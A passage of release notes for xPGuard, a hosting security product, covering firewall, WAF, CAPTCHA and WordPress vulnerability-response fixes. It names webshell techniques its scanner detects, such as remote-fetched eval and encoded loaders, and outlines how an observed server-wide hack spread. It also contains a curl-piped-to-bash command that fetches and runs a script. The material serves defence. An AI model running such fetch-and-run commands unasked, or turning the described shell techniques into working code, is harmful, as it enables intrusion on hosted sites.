- Owner rule (2026-11-13): every release reply includes the update
  commands (portal setup command; manual agent update from the GitHub
  release with the sha256 check).
- **Release 0.24.63: the CAPTCHA check is not served on the portal
  address** (2026-11-13). Netcraft (for ID.me) via Hetzner reported
  xpguardcaptcha.site/v?...&h=ahreftools.com&k=fw&u=/fcx and the same on
  app.xpguard.org as phishing on 162.55.6.159: the check page is only the
  step a firewall/IPDB-flagged visitor (Netcraft's US crawler,
  199.19.77.18) passed through on the way to ahreftools.com/fcx (account
  ahreftoo on server1.mypowerfulserver.com, 185.16.39.62); the page names
  a site only after its server confirms it hosts it and sends the visitor
  only back to that site (no open redirect). `/v` also answered on the
  portal host, so the report named app.xpguard.org: with a CAPTCHA domain
  of its own, requests for `/v` and `/v/*` on the portal host now get 301
  (GET/HEAD) or 308 to the CAPTCHA domain (host read per request from
  cfg). Tests: captcha "serves the check only on the CAPTCHA domain";
  on-portal assertions now expect the redirect; altcha-browser sets the
  CAPTCHA URL to the harness address. Open: no scanner rule yet for the
  ID.me kit at ahreftoo/public_html/fcx (needs the files).
- **Release 0.24.62: fast response reads versions right and really
  deactivates** (2026-11-13). First sent-vulnerabilities report (641
  advisories, 5,499 site results): 492 "shielded: still vulnerable after
  the update" were updates that had worked (business900
  taymapigeoncommeti: elementor 4.2.2 reported shielded, files 4.4.0):
  `currentVersion` took wp-cli's whole output, which carried PHP warnings
  ("Module imagick is already loaded"). Now `versionLine` takes the last
  line that is a version. Deactivated was 0 everywhere: `Component.Active`
  is never set (the inventory reads files), so critical plugins were never
  deactivated and blacklisted plugins never either; both now ask wp-cli
  (`pluginActive`: `plugin is-active`). The wrong shields were already
  gone (refresh after the action runs `unshieldUpdated`); `CorrectRapid`
  (each sync) records "updated" (or "gone") for open results whose site
  files now hold another version, so the report corrects itself, also for
  later nightly or manual updates. Tests: `TestVersionLine`,
  `TestCorrectRapid`, `TestRapidResponse` (noisy output, is-active).
- **Release 0.24.61: the connector reads the sent-vulnerabilities report**
  (2026-11-13). Portal only. The report queries moved to
  `server/src/vulnfeed/report.ts` (routes and connector share them);
  connector tool `vuln_sent` (master only, read): without `dispatch` the
  sends by date; with it, per server, the most common reasons sites were
  not updated (`failureReasons`), the vulnerabilities found on sites and
  the websites (filters server/action/q, paging). Test: mcp "reads the
  report of the vulnerabilities sent to the servers".
  Setup script (same day): the package step installs only missing
  packages, without `-q`/`>/dev/null`, and warns when another dnf/yum or
  cPanel update holds the package lock (the portal update on business900
  looked stuck at "Installing packages and Docker").
- **Release 0.24.60: report of the vulnerabilities sent to the servers**
  (2026-11-13). Owner: see in the Master panel which vulnerabilities were
  sent on which day, what each server did, which websites were updated and
  which not. Agent: the fast response records every site/advisory outcome
  in `cms_rapid_log` (updated, shielded, shielded_deactivated, deactivated,
  manual, failed, gone; with the reason, e.g. "site's database is not
  reachable", "premium: no update wp-cli can install") and posts them to
  `/api/agent/cms/vulns/results` (500 per request, retried until stored;
  reported rows dropped after 90 days), with a receipt of the advisory seq
  numbers each page brought. `BackfillRapid` (once) turns the earlier
  `cms_rapid|...` once-only marks of the 1 November resend into results,
  judged from the stored inventory (version changed = updated, the
  advisory's shield in the folder = shielded, else failed/manual/gone).
  Portal: migration 036 (`vuln_dispatch`, `vuln_receipts`, `vuln_results`;
  the advisories numbered before it become one dispatch "sent before this
  report existed"); every feed download, webhook delivery or resend that
  numbers advisories records a dispatch (seq range). Page Master » Plugin
  Vulnerabilities » Sent to servers (`/vuln-feed/sent`, `/:id`): sends by
  date with counts; per send the servers (received when, sites, updated,
  shielded, deactivated, not updated), the websites (filter by server,
  result, domain/account/plugin search) and the vulnerabilities found on
  sites. No web server reload. Tests: `TestRapidResponse` (results),
  `TestRapidBackfill`, `TestSyncVulnsReadsEveryPage` (receipts), portal
  vuln-feed "records each send and what the servers report back".
- **Release 0.24.59: down sites are not failed patches; resend earlier
  vulnerabilities** (2026-11-13). The fleet vulnerability report showed
  superfast at 33% (1,993 of 2,991 automatic updates "failed"); every
  failure in its agent.log was wp-cli "Error establishing a database
  connection" on suspended or broken accounts. `autoActions` (cms/vulns.go)
  now skips accounts the panel suspended (`accountSuspended`:
  /var/cpanel/suspended/<user>, DirectAdmin user.conf suspended=yes;
  `Manager.Suspended` hook) and, after a database-connection error, runs no
  further wp-cli command on that site in the pass. Both leave the KV mark
  `cms_site_down|<path>` ("suspended"/"database"), removed by the first
  wp-cli command that works. `cms.vuln_report` adds `suspended`,
  `site_down` (tried, same version, site down; no longer in `failed`) and
  `site_down_due`. Rapid response still shields such sites (files only).
  Portal: Master » Plugin Vulnerabilities » "3. Act on earlier
  vulnerabilities" (`POST /api/vuln-feed/replay {since}`, at most 90 days)
  gives the advisories published since the date new seq numbers and nudges
  the agents (owner: act on every Wordfence hole since 1 November). Agents
  read every page of `/api/agent/cms/vulns` in one sync (was one page of
  2,000 per hour). Rapid acts once per site, component version and
  advisory, so a resend never repeats work; it follows the server's
  `rapid_cvss` (7) and `rapid_deactivate` settings. No web server reload.
  Tests: `TestAutoActionsSuspendedAndDatabaseDown`,
  `TestAccountSuspendedMarkers`, `TestSyncVulnsReadsEveryPage`, portal
  vuln-feed "sends the advisories published since a date".
- **Release 0.24.58: the portal's own server updates last** (2026-11-13).
  Cause of the bulk-update resets found: 12 parallel downloads from
  business100 all completed (no concurrency limit), but in a bulk update
  business900 (which hosts the portal) updated first (local, fast), its
  new agent loaded the WAF (`waf.status` load_at = the update time) and
  the LiteSpeed reload cut every open connection to the portal: the other
  agents' downloads ("connection reset by peer" / "unexpected EOF") and
  their WebSockets. `portalHostIds` (agents/release.ts) finds the servers
  whose primary_ip is an address of the portal's public name (cached 10
  min); mass update_agent runs them last, alone, after the others
  finished; auto-update on reconnect delays them 5 minutes (others 3 s).
  Agents from 0.24.57 also download from GitHub, so the reload no longer
  touches their update. Test: mass.test.ts (portal host last, no overlap).
- **Release 0.24.57: agent updates from the GitHub release** (2026-11-13).
  After 0.24.56 (downloads uncompressed) a bulk update still failed on half
  the servers with "connection reset by peer" / "unexpected EOF" from
  162.55.6.159:443 (business900's LiteSpeed in front of the portal), even
  for agents already on 0.24.56; xPGuard's firewall there allows the fleet
  IPs, LiteSpeed's per-client limits are 10000 with no bandwidth limit
  (cause not found yet: the LiteSpeed error log is in the Apache log path
  on cPanel). Now the portal sends the release version with agent.update
  (`updateParams`) and the agent (`updater.fromRelease`) downloads the
  binary from `Releases` (GitHub, redirects only to github.com /
  *.githubusercontent.com over https), accepted only when it matches the
  portal's sha256 and the release signature; otherwise the portal's copy
  as before. Agents before 0.24.57 still download from the portal: stuck
  ones are updated by hand from GitHub once. Test: `TestUpdateFromRelease`.
- **Release 0.24.56: agent binaries sent uncompressed** (2026-11-13). 15 of
  17 agents stayed on 0.24.49 since 0.24.50; Update from the portal failed
  with "unexpected EOF" after 40 s. curl through LiteSpeed got the whole
  file (18,768,056 bytes) on business900 and business100, but curl does
  not ask for gzip: Go's HTTP client does, and @fastify/compress (global)
  sent the binary as a gzip stream without Content-Length, which ended
  early through the web server in front of the portal. `/downloads/:file`
  now has `{ compress: false }` (Content-Length always; test in
  api.test.ts fails without it: the old test asked for identity). The agent
  logs "agent update failed" with the error. Also: `/api/ipdb/summary`
  waits at most 2 s for the first IPDB build after a restart (it took
  30 s). Agents still on 0.24.49 get the fix through the portal (the fix is
  on the portal side); the owner was also given the GitHub command to
  update by hand. Separately the agents' WebSocket dropped at the portal
  restarts of the updates (expected).
- **Release 0.24.55: feed read as a stream, pages preloaded** (2026-11-13).
  After 0.24.54 with the key saved: portal pages took 40 s+, 15 of 17
  agents stayed on 0.24.49 and a manual update failed with "unexpected
  EOF" (only s1 and vps900 updated). Most likely the portal restarting:
  the feed (over 100 MB of JSON) was read whole (`res.json()`), and a
  restart downloaded it again a minute later (the 429 wait was in memory).
  Now `feedRecords` reads the response one record at a time (127 MB test
  feed: 39 MB peak heap), records go in batches of 500 (`storeBatch`,
  unnest, seq 0; changed rows numbered at the end by `number`, so agents
  never see a half-stored or backlog download), the event loop is yielded
  between batches, and `retry_at` / `last_attempt_at` are in the database
  (migration 035): a download only when the last attempt is older than the
  interval (checked every 10 minutes, first check 5 minutes after start).
  Web: every lazy page chunk is fetched while the browser is idle after
  load (`preloadPages` in App.tsx). Tests: `vuln-feed.test.ts` (stream
  across chunk boundaries, restart keeps waiting).
- **Release 0.24.54: Wordfence feed usage limit and backlog** (2026-11-12).
  The owner saved the key and pressed Test: HTTP 429. Saving tested the key
  with one feed request, then downloaded it with a second, the Test button
  sent a third; the feed endpoint takes no parameters and its usage limit
  is low. Now a key is never tested separately (a test is a download, data
  kept), a 429 stops all requests until Retry-After (else 1 hour, message
  with the time), and Test answers from the last successful download of the
  saved key (6 hours) without asking Wordfence. Also: the first full
  download is backlog until a download ever succeeded (`last_sync_at`), not
  while the table is empty: Wordfence's own webhook test had stored 2
  records, and the next successful download would have sent the whole feed
  to the agents as new; and any download with more than 1,000 unseen
  records is stored as backlog. Feed dates (UTC "YYYY-MM-DD hh:mm:ss") are
  stored as UTC. The webhook worked from the start (Wordfence's test:
  `{"ok":true,"changed":2}`). Tests: `vuln-feed.test.ts`.
- **Release 0.24.53: Master » Web Protection » Plugin Vulnerabilities**
  (2026-11-12, owner: the key belongs in the Master panel, add the webhook
  too, with test buttons; the Wordfence licence is for their plugin only,
  not used). Migration 034 `vuln_feed_config` (api_key, webhook_secret,
  last sync/webhook status; `WORDFENCE_API_KEY` env still works as a
  fallback). Routes (platform admin): `GET/PUT /api/vuln-feed` (key tested
  against Wordfence before it is saved, shown only as a hint; secret at
  least 32 characters), `POST /api/vuln-feed/test` (key), `/sync`
  (download now), `/webhook-test` (a signed sample delivery sent to the
  public webhook URL: proves the address is reachable and the signature
  check works). Webhook `POST /api/hooks/wordfence` (raw body,
  `X-Wordfence-Signature` = hex HMAC-SHA256 with the secret, X-Signature
  also accepted; Wordfence's documented payload `{vulnerabilities:
  {created, replaced, deleted}}` with full records): stored at once with
  new seq numbers, deleted ids removed, online agents nudged; works without
  the API key. Tests in `vuln-feed.test.ts` (key refused/saved/hint,
  webhook test, signed delivery stored and nudged, bad signature 401,
  delete).
- **Release 0.24.52: fast response to new plugin vulnerabilities**
  (2026-11-12, owner: the full scan stays every 72 hours for the load, but
  an exploited plugin must be stopped within hours, from the last scan's
  inventory, no new scan). Portal: `vulnfeed/service.ts` reads Wordfence
  Intelligence's v3 production feed every `VULN_FEED_HOURS` (3) with
  `WORDFENCE_API_KEY` (free key from a wordfence.com account, in
  deploy/.env; without it the feature is off and logged), table
  `vuln_feed` (migration 033, one row per affected component, `seq` for
  new/changed rows; the first import is backlog, seq 0, never sent), nudges
  online agents (`cms.vuln_sync`); agents fetch `/api/agent/cms/vulns`
  (signed, cursor; first call only takes the cursor; items published in
  the last 90 days). Agent: `core/rapidvulns.go` (hourly and on the
  nudge), `cms/rapid.go` `Rapid`: for each stored WordPress site whose
  plugin/theme/core version is in an advisory's range (score >=
  `cms.rapid_cvss`, 7, or unscored; accounts in `exclude_users` skipped;
  once per site/version/advisory, KV `cms_rapid|...`): wp-cli update
  (fixed release of the branch when the latest is a new major); if the
  version is still affected: plugin folder `.htaccess` shield (marked
  block, Apache 2.2/2.4 and LiteSpeed, read per request, no reload; the
  site's own lines kept; never through a symlink; owned by the folder's
  owner) and, for 9+ or unscored with `cms.rapid_deactivate`, `wp plugin
  deactivate`; themes/core that cannot be updated are reported. The
  shield is removed by `autoActions` once the plugin's version changed.
  Actions go through OnAutoAction (admin alert, optional user mail).
  Settings: `cms.rapid` (on), `rapid_cvss` (7), `rapid_deactivate` (on);
  Settings page rows. The scanner does not flag the shield. Tests:
  `TestRapidResponse`, `TestAdvisoryAffects`,
  `TestFleetPluginShieldNotFlagged`, portal `vuln-feed.test.ts`. Note:
  `agent-update.test.ts` times out in the session container with or
  without this change (environment).
- **Release 0.24.51: `cms.vuln_report`** (2026-11-12). The owner asked
  whether the automatic updates really patched vulnerable plugins. New read
  action (portal allow-list too): over the stored inventory, the
  vulnerable components now by cause (update due but not applied, under
  the CVSS/age setting, not on wordpress.org, no fix yet, account
  excluded) and by score band, and the outcome of every remembered
  automatic attempt (`cms_update_try|path|kind|slug|version`: updated =
  the version changed, failed = same version, removed), with the top open
  and top failed slugs. Test: `TestVulnReport`.
- **Release 0.24.50: audit reports Apache's HTTP/2 hole** (2026-11-12).
  CVE-2026-119618 (mod_http2, Apache 2.4.55-2.4.70, unauthenticated
  memory corruption/RCE, CVSS 9.8, fixed in 2.4.71 on 2026-11-11; Wordfence
  PSA pasted by the owner). `apacheH2CVE` in the stack check: Apache's
  banner (`ApacheVersion`, nil: httpd -v / apache2 -v) in the affected
  range and an active `LoadModule http2_module` (EasyApache, RHEL, Debian
  layouts): high on cPanel, medium with a "check your vendor's notice"
  line on CloudLinux and other distributions, which backport fixes
  without changing the number (CloudLinux published fixed builds).
  LiteSpeed has no mod_http2; only vps900 runs Apache in the fleet. The
  WAF cannot help (the flaw is in the HTTP/2 layer before ModSecurity).
  Test: `TestApacheHTTP2CVE`. The owner's weekly Wordfence report
  (2026-11-02..08, 497 vulnerabilities, 21 critical, e.g. Contact Form 7
  6.2-6.2.3 unauthenticated file upload) needs no change: plugin watch
  looks installed versions up in WPVulnerability daily.
- **Release 0.24.49: reflected-UDP NOTRACK off again** (2026-11-11). On
  cloud2.xmarthost.com 0.24.48 broke name resolution (hCaptcha "Could not
  resolve host", SMTP to G Suite failing, the agent offline from 07:49):
  the answers to the server's own DNS lookups were untracked, and while
  our chains let them in, the server's other firewall (firewalld, or an
  INPUT chain that accepts only ESTABLISHED,RELATED) dropped them; an
  accept in our table does not stop another table's drop. `Build` now
  always leaves `ReflectGuard` false (the render code stays, unused).
  Before turning it on again it must work with every other firewall (or
  be limited to servers with none). The SYN-only DoS counting and the
  temp-ban cap stay. Applying 0.24.49 removes the raw rules (empty
  `XPGUARD_RAW`, unhooked; nft table rebuilt). A server that 0.24.48 cut
  off cannot update itself (no DNS): stop the agent, remove the rules by
  hand, start it (see the reply of 2026-11-11). Test:
  `TestBuildLeavesDNSAnswersTracked`, `TestDoSRulesetLoads` (no notrack
  on the kernel).
- **Release 0.24.48: Hetzner DDoS, server-wide hack, REST 403** (2026-11-11).
  From the owner's three evidence zips (server1.superfastcloudhosting,
  65.109.111.76) and the adventomarketing.com ticket.
  *DDoS (2026-11-10):* a reflection attack made thousands of servers send
  SYN-ACKs and DNS/NTP answers to the server. The DoS limit counted the
  SYN-ACKs as new connections (ctstate NEW): 2.17 million DoS bans of the
  reflectors, `xg_tban4` (1,048,576) filled, every apply failed ("Hash is
  full"). The UDP answers filled conntrack (262,144): every new packet,
  HTTP and the server's own DNS lookups, was dropped. Now: (1) the DoS
  rule counts only real connection attempts (iptables `-p tcp --syn`, nft
  `tcp flags & (fin|syn|rst|ack) == syn`); (2) `Ruleset.ReflectGuard` (on
  with DoS, off with CSF) puts reflected UDP (source ports in
  `ReflectionPorts`: 19, 53, 123, 161, 389, 1900, 3283, 3389, 3702, 5353,
  10001, 11211, 37810) to the kernel's local port range (read from
  /proc/sys/net/ipv4/ip_local_port_range, `LocalPorts`) out of conntrack:
  iptables raw chain `XPGUARD_RAW` (`-j CT --notrack`, hooked in raw
  PREROUTING, removed by Remove), nft chain `reflect` at priority raw;
  the port filter (and the exempt chain) let these untracked answers in,
  only to the local port range, so a spoofed source port reaches no
  service; (3) at most `maxTempBans` (500,000) temporary bans are loaded,
  the longest left kept, the rest logged, so apply never fails on a full
  set. Hetzner's own filtering is still needed for floods larger than the
  link. Not right in the DeepSeek report: the bans were DoS bans of
  reflectors, not threat-feed IPs; ports 7780/7743 must not bind to
  localhost (the firewall REDIRECTs to them); xpguardcaptcha.site is ours.
  Tests: `TestReflectionFloodRules`, `TestTempBansCapped`,
  `TestDoSRulesetLoads` (raw chain and untracked accept on the kernel,
  both backends), `TestDoSCountsTCPOnly`.
  *Hack (2026-11-11, 130 accounts):* CageFS was off for 47 accounts and
  public_html was 755 with wp-config.php 644, so a shell on one of them
  read every site's database password, replaced the WordPress
  administrator's password hash in the database, logged in and uploaded
  shells with the wp-file-manager plugin (authenticated, not its CVE).
  None of the shells had a finding (`xpguard-agent check` on the 313
  files; note: check skips root-owned files, copy samples to another
  owner). New scanner rules (`hidden2.go`, wired in analyzePHP 6b4):
  HiddenFunctionNames (01.php: function names base64-decoded into
  variables and called), HiddenDecoder through variables ($c = $a.$b,
  04.php; `resolvedNames`), RemoteCodeEval for eval('?>'.curl_exec())
  and stream-context reads (bootstrap.inc.php, options-media.php; also
  non-ASCII variable names in `reEvalFetched`), XorEval (css.php),
  TempIncludeLoader (decoded data written to a temp file and included:
  editUsers.php, rum.php, g.php), EvalDynamicCall (eval($a[70](...))),
  FileManager with a command console even behind a login (hmhfm.php),
  standalone file managers (all of list/write/upload/delete/rename/
  mkdir/rmdir, no class/DB/site include: virus without login,
  suspicious with one: kl.php, itu.php), ZipExtract (zip.php),
  ZipSiteDeployer (setup.php: ZIP upload + .htaccess write),
  WPRemoteLogin / suspicious WPRemotePoster (a page loading wp-load.php
  that logs in or posts for any request: wp-actions.php),
  SelfReplicating (copy(__FILE__) + touch(time()+years): a.php/bots.php),
  `Htaccess.Hacked.SiteHijack` (whole site redirected away except
  wp-admin/wp-login; CleanHtaccess drops it), and
  `HTML.SEOSpam.GamblingDoorway` for saved copies of a WordPress page
  with a gambling title/description (Indonesian slot/togel words too).
  On the evidence: 42 of the real shells caught, none of the ~250 legit
  files. Audit: `wp_config_readable` (high; wp-config.php readable by
  others with every parent folder passable) and "CageFS is off for N
  accounts" (high, `cagefsctl --list-disabled`); site score -15 for the
  first. Tests: `TestFleetServerWideHack1111` (inert fixtures and look-
  alikes that stay clean), `TestCrossAccountPivotReported`.
  Owner to know: DeepSeek's 313 "webshells" include many legit files
  (BlogVault/MalCare `bv_connector_*.php` and hash-named restore files,
  contact forms, app pages such as kksite's): restore those from
  `/root/quarantine-20261111/`. Still missed (review by hand): password
  uploader/deleter pairs (wp-uploading.php, wp-delete.php), adminer
  renamed (admi.php), dildarte's obfuscated files.
  *REST 403 (adventomarketing.com, Jetpack):* CRS 920540 (JSON \u
  escapes) blocked REST writes on LiteSpeed (Apache skips it through the
  exclusion's range). The WP REST exclusion now removes 920540 and sets
  `tx.xg_no_uesc`, removed in phase 2 (7700981) for LiteSpeed. Test:
  `TestWPRestWriteSkipsUnicodeEscapeRule`.
- **Release 0.24.47: the portal sees the real address of visitors its own
  server passes on** (2026-11-08). The owner's DeepSeek check of business900
  (ERR_QUIC_PROTOCOL_ERROR on app.xpguard.org at 00:52) found: the failure
  was browser↔Cloudflare QUIC (the owner's request never reached the
  origin; the owner has since paused Cloudflare), a cPanel config rebuild
  restart at 00:42 (68 × 503 for 16 s), and 429s on `/v` with
  162.55.6.159 (business900 itself) among the top sources. That address is
  the agent's portal pass-through (0.24.36): LiteSpeed's ProxyPass in
  front of the portal names the agent, so every banned/IPDB visitor of a
  business900 site looked like one address to the portal (one /v rate
  limit; passes refused as "solved from another address"; wrong addresses
  in reports). Now the agent adds `X-XPGuard-Visitor: <ip> <ts>
  <server_id> <sig>` (Ed25519 over `xg-visitor-v1:<server_id>:<ip>:<ts>`,
  a visitor's own header dropped), and the portal's `visitorIP` takes it
  only when the request comes from one of the master account's servers,
  the timestamp is within 120 s and the signature matches that server's
  key (`agentVisitor` in proxy.ts; keys loaded with the own servers). A
  website hosted on business900 cannot forge it. Tests: agent
  `TestPortalDomainOnThisServerPassesThrough` (header set, forged one
  dropped), portal proxy.test.ts (own server only, forged, swapped
  address, replayed). Also from that report, not changed: with
  Cloudflare paused, browsers reach LiteSpeed's own HTTP/3 directly; the
  origin's default certificate CN was www.xpguardcaptcha.site for
  app.xpguard.org (check that its SANs cover app.xpguard.org).
- **Release 0.24.46: daily health check** (2026-11-08). The owner wants
  one command to run on 3-4 servers a day and paste back. New
  `deploy/xpguard-health.sh` (read-only; `curl -fsSL
  https://raw.githubusercontent.com/xmarthost/xmartguard/main/deploy/xpguard-health.sh
  | bash`, optional hours argument, default 24): server load/memory/swap
  activity/disk/connections; agent version, service restarts, agent starts
  and updates, warnings/errors by message, last errors; every LiteSpeed
  restart from `lsrestart.log` with its likely cause (xPGuard WAF reload
  within 90 s, agent start within 150 s, midnight log rotation,
  CSPLiteSpeed cron minutes, else cPanel/other); 5xx by website, 503/508,
  addresses; LSAPI max children by account; CloudLinux faults; crashes and
  OOM kills; ipset sizes, WAF self-test, include, CAPTCHA settings, site
  page check, CAPTCHA passes/withdrawals; CMS update results and failure
  reasons; scanner counters; monitor events. Paths can be overridden by
  XG_* variables for testing. For the restart cause the agent now logs
  each of its reloads: `msg="web server reloaded for the WAF rules"` with
  the files that changed (`changed=`) and `urgent=` (also the repeated
  CAPTCHA pass refresh). Tried with fake logs here (attribution of the
  three cause kinds, 5xx counting); shellcheck clean.
- **Release 0.24.45: WordPress updates write files directly** (2026-11-08).
  business500's agent log had 5,090 "CMS automatic action failed", most
  "Warning: Could not create directory .../wp-content/upgrade/<slug>-…
  Error: No plugins updated". Checked with the owner: wp-content and
  wp-content/upgrade belong to the site's user (755), quotas are free, no
  root-owned upgrade folder on the server. Cause: wp-cli runs as the site's
  owner (runuser), but the wp-cli script (cPanel WP Toolkit's `wp`) belongs
  to root; WordPress's get_filesystem_method() compares the owner of a
  file it creates with getmyuid() (the running script's owner), finds them
  different and falls back to FTP, which has no credentials. Now every
  wp-cli call gets `--exec=if(!defined('FS_METHOD'))define('FS_METHOD',
  'direct');` (runs before WordPress loads; a site's own FS_METHOD stays).
  Safe because the command already runs as the site's owner. Not tested
  against a live WordPress here (wordpress.org is blocked in this
  container); owner to watch the next CMS run's log. One other failure:
  allceeda "Permission denied" reading its own wp-config.php (600, owner
  allceeda) under runuser: asked the owner to test reading it as the user.
  Test `TestWPCLISkipsSiteCode` covers the argument.
- **Release 0.24.44: a shared pass value is withdrawn once, not every two
  minutes** (2026-11-08). business500's agent log: "CAPTCHA pass cookie sent
  from an address it was not given to: value withdrawn" for 87.81.231.117
  slot 1 every ~2 minutes. Since 0.24.41 a withdrawn value leaves the WAF
  only with the next background reload (up to 2 h), but the quiet time was
  still 2 minutes, so each new report withdrew the slot again and broke the
  passes of every other visitor on that slot each time. Now: quiet 3 hours
  (until that reload), and a pass counts as given to the visitor's network
  (IPv4 /16, IPv6 /64), since relays, VPNs and phones move within one
  (87.81.0.0/16 is such a relay). Test `TestWithdrawOncePerReload`. Same
  check of business500 (owner's stats): no LiteSpeed crashes (the "Core
  dump is enabled" lines are start notices), swap full but not in use
  (vmstat si/so ~0, 31 GB RAM available), 3 OOM kills of one account's
  lsphp in its CloudLinux memory limit (UID 1117), LVE memory faults for a
  few accounts (aqglassshowerdoo 381, jukincpanel 135, stabiliz 66) and
  NPROC faults for liberato (235): per-account limits, not xPGuard.
  kayzoe.com's 500s are a scanner hitting `?rest_route=/` paths. Open:
  xPGuard's "CMS automatic action failed" (5,090 in the log, weekly retry
  per plugin version) and "portal connection lost" (2,248); asked the
  owner for sample lines.
- **Release 0.24.43: an agent restart does not restart the web server**
  (2026-11-07). The owner's DeepSeek run on business500 (read-only) found
  LiteSpeed's own restart log `/usr/local/lsws/logs/lsrestart.log` (date
  as "Sat Nov  7 08:49:19 PM PKT 2026"; error_log was rotated and LSWS
  6.3.7 writes "shutting down gracefully", so the owner's grep gave 0):
  23-53 restarts a day since Nov 1 (430 a day Oct 9-15, the install week),
  so the 48-hour updates did not start them. Verified points: each agent
  update was followed ~30 s later by a LiteSpeed restart (agent start
  01:31:10 → restart 01:31:41 etc.). Cause in our code: the WAF's first
  apply at start (`Manager.Run`) ran before the 10-minute page checks, so
  it rendered rules without the site page's pass values / hostname page
  and differed from disk; the check then changed them back (two restarts
  per update). Now the pages' last check results are kept in the KV
  `central_captcha_pages` (`saveCentralPages` after each check,
  `loadCentralPages` before the WAF starts): an agent update with no rule
  change writes identical rules and does not reload. Also: "login attack
  from many addresses" was logged every 20 s while its reload waited for
  the gap; now once per change of the site list. Other restart sources on
  business500 are not xPGuard: `/etc/cron.d/CSPLiteSpeed` runs
  `/usr/bin/update_lswsv2` at :04 and `/usr/bin/CSPUpdate -u LiteSpeed` at
  :43 every hour (a LiteSpeed licence/update tool, not from an RPM), and
  cPanel maps apachectl to `lswsctrl` (every cPanel httpd restart is a
  LiteSpeed restart). Also seen: swap 99.9 % used, load 11-12, 171-189
  lsphp, LSAPI_CHILDREN 20 saturated. DeepSeek points that were wrong:
  xpguardcaptcha.site is the portal's own CAPTCHA domain, not a third
  party; ports 7780/7743 must listen on the server's addresses (the
  firewall REDIRECTs to them, port mode uses 7743); chained ModSecurity
  rule lines carry no id by design; the 28k hosting list is an
  ipMatchFromFile radix lookup (cheap), and the CAPTCHA never applies to
  the PK-whitelisted visitors (WAF off for them). Test
  `TestCentralPagesKeptAcrossRestarts`.
- **Release 0.24.42: pass values for a week, no daily reload** (2026-11-07).
  The owner asked why even 1-3 restarts a day: 0.24.41 still reloaded once
  a day for the new day's pass-cookie values, now on every server with the
  site page. `SitePasses.Slots` now gives each slot today's value and those
  of the whole UTC week (days since the epoch / 7) plus the two days
  before it, so the rendered rules change only with the week; the
  gateLoop re-applies at a new week with ApplyBackground (rides on the
  next reload, at most 2 h), and the last day of a week is in the next
  week's values, so passes given before that reload stay good. The
  server's own login-page CAPTCHA (GateWanted) keeps its daily reload.
  `Used` accepts a pass given in the last two days (cookie life) and a
  value from another address now changes every value of its slot in the
  window (was today's and yesterday's only). Restarts left for the
  portal's CAPTCHA: one per release, one with a background reload per
  week, and the pass list only where the site page cannot be served.
  The "0 restarts on earlier days" in the owner's check is most likely
  the rotated error_log (asked to confirm with head -1). Test
  `TestPassValuesForTheWeek`.
- **Release 0.24.41: no LiteSpeed restart per CAPTCHA pass** (2026-11-07).
  Customers on business500, business300 and websoulhost business200 (PK,
  whitelisted) saw ERR_CONNECTION_CLOSED / QUIC errors. Checked: the
  firewall and WAF never touched those addresses (country whitelist:
  firewall RETURN, WAF ruleEngine Off), firewall code unchanged for 72 h,
  conntrack 5k/262k, no LiteSpeed crash. Found: LiteSpeed graceful
  restarts every ~20 minutes (43 today on business500); the restart times
  match the agent's WAF load times exactly (19:26:50 PKT = 14:26:52 UTC,
  20:13:47 = 15:13:49). Cause: every solved CAPTCHA (mostly firewall
  IPDB visitors in portal mode) put the address on the WAF pass list and
  reloaded within 30 s. Fix: the site page (`/xpguard-verify/`, global
  alias) is now set up whenever the portal's check is on (any mode,
  `captcha.SitePageWanted`), and every pass goes back through it with a
  pass cookie the WAF accepts (gate and IPDB/Tor POST via
  `tx.xg_passed`): site page frame sets it (0.24.38); the hostname page
  forwards to `https://<site>/xpguard-verify/#xgpass=<v>&m=<s>&u=<path>`
  and the portal's own page redirects there; the site page sets the
  cookie from the fragment (never sent to a server) and goes on. The
  agent's `captcha.sitepass` now works in every mode, lifts a firewall ban
  or IPDB block at once (ipset, `centralLiftBan`) and records the pass
  list without a reload (`centralPassRecord`). Also: a withdrawn cookie
  value is applied with the next background reload (was its own reload);
  the site page goes out of use only after 3 failed 10-minute checks in a
  row (one slow answer changed the WAF); the daily pass-value rotation
  (one reload a day) also runs where the site page is in use. Old agents
  and servers whose page does not work keep the pass list (portal falls
  back on "unknown action" / "not in use"). Remaining reload sources: a
  release or a real rule/setting change; the daily pass-value rotation;
  the pass list only where the site page cannot be served; background
  lists at most every 2 h (ListReloadGap). Tests: core
  `TestSiteModeWithoutPortFallsBack` (portal mode gives instant passes,
  3-failure rule), portal captcha.test.ts (hostname and portal ways back),
  Chromium tests (portal page → site page → cookie on the website; bad
  fragment or `//evil` sets nothing; hostname page → site page → cookie).
  The patabook.pk NXDOMAIN and cPanel :2083 aborts are not explained by
  this (not LiteSpeed); asked the owner for the customer-side DNS test.
- **Release 0.24.40: move a server to another account** (2026-11-06).
  The owner wants cloud2.xmarthost.com moved from a customer account to the
  main one with its stats; there was no way. Now the install command of
  the account to move to, run on an enrolled server, moves it: install.sh
  sees an enrolled agent and runs `xpguard-agent transfer --token T`; the
  agent signs `xg-transfer-v1:<server_id>:<sha256(token)>:<ts>` with its
  key and posts it to `/api/agent/transfer`. The portal checks the
  signature (root on that server), the token (unused, unexpired, of the
  new account), the 10-minute timestamp, the plan's server limit and a
  trial's once-per-server rule, then moves `servers.account_id` and the
  server's history (audit_events, captcha_events, ipdb_reports,
  waf_name_reports; not enrollment_tokens or trial_hosts), uses the token,
  logs `server.moved_out` / `server.moved_in` in both accounts and closes
  the agent's connection so it reconnects as the new account's. Same id,
  settings on the server and metrics unchanged. A token of the account it
  is already in moves nothing and stays unused (install.sh then says it is
  already installed, as before). An agent older than 0.24.40 has no
  `transfer`: install.sh says to let it update first. Add Server page
  says so in one line. Tests: portal api.test.ts "moving a server to
  another account" (wrong key, token swap, stale, move, old account loses
  it, history moved, audit, replay, same account); agent
  `TestTransferSignsForTheToken`.
- **Release 0.24.39: a passed visitor's login post is not refused for an
  IPDB address** (2026-11-06). Security review of 0.24.38 for the owner:
  the pass cookie let a visitor past the CAPTCHA gate, but the IPDB and
  Tor POST blocks only skip the pass list (which waits for a reload), so
  an IPDB-listed visitor (the owner's VPN) who passed was refused its
  login post with 403; the old port mode had the same gap. Now a form
  post with a valid pass-cookie value is marked (rules IDCentralPassPost
  7701910+slot, `tx.xg_passed`) before the RBL POST rules, which skip it,
  and the use is reported with the address like IDCentralPassUsed, so a
  value shared with other addresses is withdrawn. Tests:
  `TestSitePageRedirect` (rules, order), `TestSitePageOnApache` (IPDB login
  post: 200 with the cookie, refused with a wrong one; 403 with the cookie
  before this fix).
- **Release 0.24.38: instant pass on the site page** (2026-11-06). The
